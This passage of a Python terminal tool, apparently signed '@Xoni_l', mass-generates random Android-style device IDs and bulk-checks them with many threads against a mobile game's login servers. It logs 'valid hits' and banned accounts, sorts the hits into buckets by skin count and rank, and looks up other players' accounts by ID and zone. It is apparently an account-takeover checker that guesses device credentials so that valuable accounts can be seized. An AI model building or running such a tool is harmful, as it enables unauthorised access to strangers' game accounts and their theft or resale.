    for f in glob.glob("*.txt"):
        if f not in txt_files: txt_files.append(f)
    if not txt_files:
        print(f"  {Fore.RED}No .txt files found!{Style.RESET_ALL}")
        input(f"\n  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}"); return

    for i, f in enumerate(txt_files[:20], 1):
        print(f"  {Fore.YELLOW}[{i}]{Style.RESET_ALL} {os.path.relpath(f,'.')}")
    print(f"  {Fore.YELLOW}[0]{Style.RESET_ALL} Back")
    end_section()
    choice = input(f"  {Fore.CYAN}▸ Choice: {Style.RESET_ALL}").strip()
    if choice == '0': return
    try:
        idx = int(choice) - 1
        if not (0 <= idx < len(txt_files)): return
        input_file = txt_files[idx]
    except: return

    with open(input_file, 'r', encoding='utf-8', errors='ignore') as f:
        devices = [l.strip() for l in f if l.strip()]
    if not devices:
        print(f"  {Fore.RED}No devices.{Style.RESET_ALL}")
        input(f"\n  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}"); return

    try:
        threads = int(input(f"  {Fore.CYAN}▸ Threads {Fore.WHITE}[default 30]: {Style.RESET_ALL}").strip() or "30")
    except: threads = 30

    display = LiveDisplay()
    display.stats['total'] = len(devices)

    def render_loop():
        while display.running:
            display.render()
            time.sleep(1)
    threading.Thread(target=render_loop, daemon=True).start()

    def worker(dev):
        try:
            res = check_device_live(dev)
            display.update(res)
            return res
        except Exception as e:
            res = {'device_id': dev, 'success': False, 'error': str(e)}
            display.update(res)
            return res

    try:
        with ThreadPoolExecutor(max_workers=threads) as ex:
            futures = {ex.submit(worker, dev): dev for dev in devices}
            for fut in as_completed(futures):
                pass
    except KeyboardInterrupt:
        pass

    display.running = False
    time.sleep(1.5)

    clear_screen()
    st = display.stats
    elapsed = time.time() - display.start_time

    print(f"""{Fore.CYAN}
  ╭──────────────────────────────────────────────────────────╮
  │  {Fore.GREEN}✅ LIVE CHECK COMPLETE{Fore.CYAN}                                │
  ╰──────────────────────────────────────────────────────────╯{Style.RESET_ALL}
""")
    section("Final Summary")
    print(f"  {Fore.CYAN}📊 Total Checked{Style.RESET_ALL}   : {Fore.WHITE}{st['processed']:,}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}⏱️  Time Elapsed{Style.RESET_ALL}    : {Fore.WHITE}{elapsed:.1f}s{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}⚡ Speed{Style.RESET_ALL}            : {Fore.WHITE}{st['processed']/max(elapsed,0.01):.2f}/s{Style.RESET_ALL}\n")
    print(f"  {Fore.GREEN}✅ Valid Hits{Style.RESET_ALL}       : {Fore.GREEN}{st['hits']:,}{Style.RESET_ALL}")
    print(f"  {Fore.RED}🚫 Banned{Style.RESET_ALL}           : {Fore.RED}{st['banned']:,}{Style.RESET_ALL}")
    print(f"  {Fore.RED}❌ Failed{Style.RESET_ALL}           : {Fore.RED}{st['failed']:,}{Style.RESET_ALL}")
    print(f"  {Fore.GREEN}🔐 V2L Active{Style.RESET_ALL}       : {Fore.GREEN}{st['v2l_active']:,}{Style.RESET_ALL}\n")
    print(f"  {Fore.YELLOW}┌─ Skin Categories ──────────────────────────┐{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}│{Style.RESET_ALL} 1  - 10   : {Fore.YELLOW}{st['skin_1_10']:,}{Style.RESET_ALL} accounts")
    print(f"  {Fore.CYAN}│{Style.RESET_ALL} 20 - 50   : {Fore.YELLOW}{st['skin_20_50']:,}{Style.RESET_ALL} accounts")
    print(f"  {Fore.CYAN}│{Style.RESET_ALL} 50 - 100  : {Fore.YELLOW}{st['skin_50_100']:,}{Style.RESET_ALL} accounts")
    print(f"  {Fore.CYAN}│{Style.RESET_ALL} 100+      : {Fore.MAGENTA}{st['skin_100_plus']:,}{Style.RESET_ALL} accounts")
    print(f"  {Fore.CYAN}│{Style.RESET_ALL} 👑 Highest: {Fore.MAGENTA}{st['highest_skin']}{Style.RESET_ALL} ({st['highest_skin_ign']})")
    print(f"  {Fore.YELLOW}└──────────────────────────────────────────────┘{Style.RESET_ALL}")
    end_section()
    print(f"  {Fore.CYAN}📁 Live JSONL: {FILES['live']}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}📁 Valid devices: {FILES['devices_valid']}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}📁 Banned: {FILES['banned']}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}📁 Skin buckets: {FOLDERS['skin_buckets']}/{Style.RESET_ALL}")

    input(f"\n  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}")

# ────────────────────────────────────────────────────────────────
# SINGLE LIVE CHECK
# ────────────────────────────────────────────────────────────────
def run_single_live():
    print_header("🔍 SINGLE LIVE CHECK")
    section("Input")
    dev = input(f"  {Fore.CYAN}▸ Device ID: {Style.RESET_ALL}").strip()
    end_section()
    if not dev: return

    print(f"  {Fore.YELLOW}⏳ Checking...{Style.RESET_ALL}\n")
    res = check_device_live(dev)

    if res.get('banned'):
        section("🚫 Banned")
        print(f"  {Fore.RED}{res['ban_status']}{Style.RESET_ALL}")
        end_section()
    elif res.get('success'):
        section("✅ Account Found")
        print(f"  {Fore.CYAN}📱 Device{Style.RESET_ALL}    : {Fore.WHITE}{dev[:45]}...{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}🆔 Account{Style.RESET_ALL}   : {Fore.YELLOW}{res['account_id']}{Style.RESET_ALL}  ({Fore.YELLOW}{res['zone_id']}{Style.RESET_ALL})")
        print(f"  {Fore.CYAN}👤 Nickname{Style.RESET_ALL}  : {Fore.GREEN}{res['nickname']}{Style.RESET_ALL}  (Lv.{res['level']})")
        rc = Fore.MAGENTA if "mythic" in str(res['rank']).lower() else Fore.CYAN if "legend" in str(res['rank']).lower() else Fore.WHITE
        print(f"  {Fore.CYAN}🏆 Rank{Style.RESET_ALL}      : {rc}{res['rank']}{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}⭐ Max Rank{Style.RESET_ALL}  : {Fore.YELLOW}{res['highest_rank']}{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}🦸 Heroes{Style.RESET_ALL}    : {Fore.YELLOW}{res['heroes']}{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}🎨 Skins{Style.RESET_ALL}     : {Fore.YELLOW}{res['skins']}{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}🔐 V2L{Style.RESET_ALL}       : {Fore.GREEN if res['v2l']=='ACTIVE' else Fore.YELLOW}{res['v2l']}{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}📅 Created{Style.RESET_ALL}   : {res['created_at'] or 'N/A'}")
        end_section()
    else:
        section("❌ Failed")
        print(f"  {Fore.RED}Error: {res.get('error')}{Style.RESET_ALL}")
        end_section()

    input(f"  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}")

# ────────────────────────────────────────────────────────────────
# LOOKUP BY ID & ZONE ID
# ────────────────────────────────────────────────────────────────
def run_lookup():
    print_header("🔎 LOOKUP BY ID & ZONE ID")
    section("Enter Target")
    acc_id = input(f"  {Fore.CYAN}▸ Account ID: {Style.RESET_ALL}").strip()
    zone_id = input(f"  {Fore.CYAN}▸ Zone ID:    {Style.RESET_ALL}").strip()
    device = input(f"  {Fore.CYAN}▸ Device ID (required real device): {Style.RESET_ALL}").strip()
    end_section()

    if not acc_id or not zone_id or not device:
        print(f"  {Fore.RED}❌ All fields required (real device needed){Style.RESET_ALL}")
        input(f"\n  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}"); return

    print(f"  {Fore.YELLOW}⏳ Connecting...{Style.RESET_ALL}")

    acc, zone, stat = GameLogin(device).run()
    if not acc:
        print(f"  {Fore.RED}❌ Device login failed: {stat}{Style.RESET_ALL}")
        input(f"\n  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}"); return
    print(f"  {Fore.GREEN}✓ Device login OK{Style.RESET_ALL}")

    try:
        with GameConn(device) as conn:
            if not conn.login_srv(): print(f"  {Fore.RED}❌ Login failed{Style.RESET_ALL}"); input(f"\n  {Fore.YELLOW}Enter...{Style.RESET_ALL}"); return
            if not conn.get_gs(): print(f"  {Fore.RED}❌ Game server failed{Style.RESET_ALL}"); input(f"\n  {Fore.YELLOW}Enter...{Style.RESET_ALL}"); return
            if not conn.conn_gs(): print(f"  {Fore.RED}❌ Connect failed{Style.RESET_ALL}"); input(f"\n  {Fore.YELLOW}Enter...{Style.RESET_ALL}"); return

            print(f"  {Fore.YELLOW}⏳ Looking up Account {acc_id}...{Style.RESET_ALL}")
            look = conn.lookup(int(acc_id))
            if not look:
                print(f"  {Fore.RED}❌ Account not found{Style.RESET_ALL}")
                input(f"\n  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}"); return

            pd = {}
            if isinstance(look, dict):
                if isinstance(look.get(0), list) and look[0] and isinstance(look[0][0], dict): pd = look[0][0]
                elif isinstance(look.get(0), dict): pd = look[0]
                else: pd = look

            skin = conn.skin_info(int(acc_id), int(zone_id))
            skin = skin if isinstance(skin, dict) else {}
            role = conn.role_info(int(acc_id), int(zone_id))
            role = role if isinstance(role, dict) else {}

            nick = pd.get(2) or skin.get(2) or role.get(2) or f"Player_{acc_id}"
            level = pd.get(3) or skin.get(3) or role.get(3) or 1
            skins = skin.get(10) if skin.get(10) is not None else pd.get(83,0)
            heroes = skin.get(9) if skin.get(9) is not None else role.get(9,0)
            cr = pd.get(8) or skin.get(6,0) or role.get(8,0) or 0
            mr = pd.get(95) or skin.get(15,0) or role.get(9,0) or 0

            cur = map_rank(cr)
            high = map_rank(mr) if mr else cur

            section("Lookup Result")
            print(f"  {Fore.CYAN}🆔 Account{Style.RESET_ALL}    : {Fore.YELLOW}{acc_id}{Style.RESET_ALL}  ({Fore.YELLOW}{zone_id}{Style.RESET_ALL})")
            print(f"  {Fore.CYAN}👤 Nickname{Style.RESET_ALL}  : {Fore.GREEN}{nick}{Style.RESET_ALL}  (Lv.{level})")
            print(f"  {Fore.CYAN}🏆 Rank{Style.RESET_ALL}      : {Fore.MAGENTA}{cur}{Style.RESET_ALL}")
            print(f"  {Fore.CYAN}⭐ Max Rank{Style.RESET_ALL}  : {Fore.YELLOW}{high}{Style.RESET_ALL}")
            print(f"  {Fore.CYAN}🦸 Heroes{Style.RESET_ALL}    : {heroes}")
            print(f"  {Fore.CYAN}🎨 Skins{Style.RESET_ALL}     : {skins}")
            end_section()

            with SAVE_LOCK:
                with open(FILES["lookup"], 'a', encoding='utf-8') as f:
                    f.write(f"\n{'═'*60}\n")
                    f.write(f"Account ID : {acc_id}\nZone ID : {zone_id}\n")
                    f.write(f"Nickname : {nick}\nLevel : {level}\n")
                    f.write(f"Rank : {cur}\nMax Rank : {high}\n")
                    f.write(f"Heroes : {heroes}\nSkins : {skins}\n")
                    f.write(f"{'═'*60}\n")
            print(f"  {Fore.GREEN}✓ Saved{Style.RESET_ALL}")
    except Exception as e:
        print(f"  {Fore.RED}❌ Error: {e}{Style.RESET_ALL}")

    input(f"\n  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}")

# ────────────────────────────────────────────────────────────────
# GENERATOR
# ────────────────────────────────────────────────────────────────
def run_generator():
    print_header("🔨 GENERATE DEVICE IDs")
    section("Configuration")
    try:
        size_mb = float(input(f"  {Fore.CYAN}▸ Size in MB {Fore.WHITE}[default 10]: {Style.RESET_ALL}").strip() or "10")
    except: size_mb = 10.0
    end_section()

    target = int((size_mb * 1024 * 1024) / AVG_BYTES_PER_LINE * 1.02)
    print(f"  {Fore.YELLOW}⏳ Generating {target:,} devices...{Style.RESET_ALL}\n")

    with open(FILES["generated"], 'w', encoding='utf-8') as f:
        for i in range(target):
            f.write(f"and_{''.join(random.choices(HEX_CHARS,k=32))}{''.join(random.choices(HEX_CHARS,k=16))}{uuid.uuid4()}\n")
            if i % 100000 == 0 and i > 0:
                sys.stdout.write(f"\r  {Fore.CYAN}Progress: {i:,}/{target:,}{Style.RESET_ALL}")
                sys.stdout.flush()

    print(f"\n  {Fore.GREEN}✓ Generated {target:,} devices{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}📁 {FILES['generated']}{Style.RESET_ALL}")
    input(f"\n  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}")

# ────────────────────────────────────────────────────────────────
# STATS
# ────────────────────────────────────────────────────────────────
def run_stats():
    print_header("📊 STATISTICS")
    def cnt(fp):
        try:
            with open(fp, 'r', encoding='utf-8') as f:
                return len([l for l in f if l.strip()])
        except: return 0

    section("File Counts")
    print(f"  {Fore.CYAN}🔨 Generated{Style.RESET_ALL}      : {Fore.WHITE}{cnt(FILES['generated']):,}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}✅ Valid Hits{Style.RESET_ALL}     : {Fore.GREEN}{cnt(FILES['all_hits']):,}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}🚫 Banned{Style.RESET_ALL}         : {Fore.RED}{cnt(FILES['banned']):,}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}🔎 Lookups{Style.RESET_ALL}        : {Fore.YELLOW}{cnt(FILES['lookup']):,}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}📡 Valid Devices{Style.RESET_ALL}  : {Fore.GREEN}{cnt(FILES['devices_valid']):,}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}📡 Live JSONL{Style.RESET_ALL}     : {Fore.CYAN}{cnt(FILES['live']):,}{Style.RESET_ALL}")
    print()
    print(f"  {Fore.YELLOW}── Skin Buckets ──{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}1  - 10  : {Fore.YELLOW}{cnt(FILES['skin_1_10']):,}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}20 - 50  : {Fore.YELLOW}{cnt(FILES['skin_20_50']):,}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}50 - 100 : {Fore.YELLOW}{cnt(FILES['skin_50_100']):,}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}100+     : {Fore.MAGENTA}{cnt(FILES['skin_100_plus']):,}{Style.RESET_ALL}")
    end_section()

    input(f"  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}")

def run_cleanup():
    import shutil
    print_header("🗑️ CLEAN OUTPUT")
    confirm = input(f"  {Fore.RED}Delete all output files? (y/n): {Style.RESET_ALL}").strip().lower()
    if confirm == 'y':
        shutil.rmtree(OUTPUT_DIR, ignore_errors=True)
        ensure_dirs()
        print(f"  {Fore.GREEN}✓ Output cleaned!{Style.RESET_ALL}")
    input(f"\n  {Fore.YELLOW}Press Enter...{Style.RESET_ALL}")

# ────────────────────────────────────────────────────────────────
# MAIN MENU
# ────────────────────────────────────────────────────────────────
def main():
    ensure_dirs()
    while True:
        print_banner()
        print(f"  {Fore.YELLOW}▸ MAIN MENU{Style.RESET_ALL}\n")
        print(f"  {Fore.GREEN}[1]{Style.RESET_ALL}  🔨 Generate Device IDs")
        print(f"  {Fore.GREEN}[2]{Style.RESET_ALL}  🔍 Single Live Check")
        print(f"  {Fore.GREEN}[3]{Style.RESET_ALL}  📦 Bulk Live Check  {Fore.YELLOW}(skin buckets + ban fix){Style.RESET_ALL}")
        print(f"  {Fore.GREEN}[4]{Style.RESET_ALL}  🔎 Lookup by ID & Zone ID")
        print(f"  {Fore.GREEN}[5]{Style.RESET_ALL}  📊 Statistics")
        print(f"  {Fore.GREEN}[6]{Style.RESET_ALL}  🗑️ Clean Output Files")
        print(f"  {Fore.RED}[0]{Style.RESET_ALL}  Exit\n")
        print(f"  {Fore.CYAN}{'─' * 58}{Style.RESET_ALL}")
        choice = input(f"  {Fore.CYAN}➜ Select: {Style.RESET_ALL}").strip()
        if choice == '0':
            print(f"\n  {Fore.GREEN}✓ Goodbye · @Xoni_l{Style.RESET_ALL}\n"); break
        elif choice == '1': run_generator()
        elif choice == '2': run_single_live()
        elif choice == '3': run_bulk_live()
        elif choice == '4': run_lookup()
        elif choice == '5': run_stats()
        elif choice == '6': run_cleanup()
        else: print(f"  {Fore.RED}Invalid choice.{Style.RESET_ALL}"); time.sleep(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n  {Fore.YELLOW}Stopped by user.{Style.RESET_ALL}")
    except Exception as e:
        print(f"\n  {Fore.RED}Error: {e}{Style.RESET_ALL}")
        import traceback; traceback.print_exc()
